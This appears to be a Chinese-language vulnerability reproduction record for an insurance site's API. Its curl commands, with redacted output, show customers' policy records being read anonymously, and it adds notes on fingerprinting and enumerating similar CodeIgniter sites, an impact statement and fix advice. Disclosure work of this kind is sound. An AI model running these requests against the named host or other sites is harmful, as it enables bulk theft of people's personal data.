### 复现记录（2026-11-12 19:44–19:57 UTC，curl --noproxy '*' 直连，响应逐字节比对 md5）

# 主判据：全新会话，无 Cookie / 无 Authorization
$ curl -sk --noproxy '*' "https://moonex.ltd/index.php/api/mypolicies"
HTTP/2 200
content-type: application/json; charset=utf-8
x-powered-by: PHP/8.4.27
set-cookie: ci_sessions=<NEW>; path=/; HttpOnly
{"error_code":"valid","data":[
  {"policy_id":"<REDACTED_POLICY_ID>","name":"<REDACTED_NAME_1>","dob":"<REDACTED_DOB>",
   "expriy_date":"2026-09-09 21:36:10","amount":"50","title":"GOLD","coverage":"10000"},
  {"policy_id":"<REDACTED_POLICY_ID>","name":"<REDACTED_NAME_2>","dob":"<REDACTED_DOB>", ...}
]}
# 判据：200 + error_code="valid" + data[] 内含 name/dob/policy_id/amount/coverage 真实业务字段
#      set-cookie 每发新发一个 ci_sessions ⇒ 是实时 DB 查询回显，不是 CDN/框架缓存

# 对照 1：参数被服务端忽略（不是 IDOR，是彻底没有鉴权与数据隔离）
$ for u in 99999999 0 -1 2; do
    curl -sk --noproxy '*' "https://moonex.ltd/index.php/api/mypolicies?user_id=$u" -o "r_$u.json"
  done
$ md5sum r_*.json
# 全部 = 3803a58002407db7ae10a4c7bffd873d（与无参响应一致）

# 对照 2：伪造/失效凭据不影响结果（排除"某个默认会话正好生效"）
$ curl -sk --noproxy '*' \
    -H "Cookie: ci_sessions=deadbeefdeadbeefdeadbeefdeadbeefdeadbeef" \
    -H "Authorization: Bearer test" \
    "https://moonex.ltd/index.php/api/mypolicies" | md5sum
# 仍为 3803a58002407db7ae10a4c7bffd873d

# 对照 3：POST 亦然（方法不拘）
$ curl -sk --noproxy '*' -X POST -H "Content-Type: application/json" \
    -d '{"user_id":"22548845"}' "https://moonex.ltd/index.php/api/mypolicies" | md5sum
# 仍为 3803a58002407db7ae10a4c7bffd873d

### 指纹与扩散面（同族 CodeIgniter 站点复用要点）
- x-powered-by: PHP/8.4.27 + ci_sessions Cookie + /index.php/<class>/<method> 形态 ⇒ CodeIgniter 4 默认路由
- 同一 API 命名空间下常并存其它未加过滤器的 controller/method：拿到 /api/mypolicies 后按
  /index.php/api/<同前缀方法名> 做只读枚举（用不存在的方法做 404 阴性对照）
- 判据是「字段级」而非「状态码」：必须看到 name/dob/policy_id 这类业务字段才算成立；
  只回 {"error_code":"..."} 的 200 不算

### 影响
- 匿名批量读取客户保单个人信息（姓名、出生日期、保单号、保额、险种、到期时间），
  无速率限制、无会话绑定，可直接脚本化全量拉取
- 属 GDPR/DPDP 类个人数据泄露，且保单号可作后续客服社工/业务欺诈的关联键

### 修复方向
- 必须在控制器层加身份校验（session/token）并按 user_id 做数据归属过滤，
  不能依赖前端隐藏参数；同时对返回字段做最小化（dob 等敏感字段应脱敏）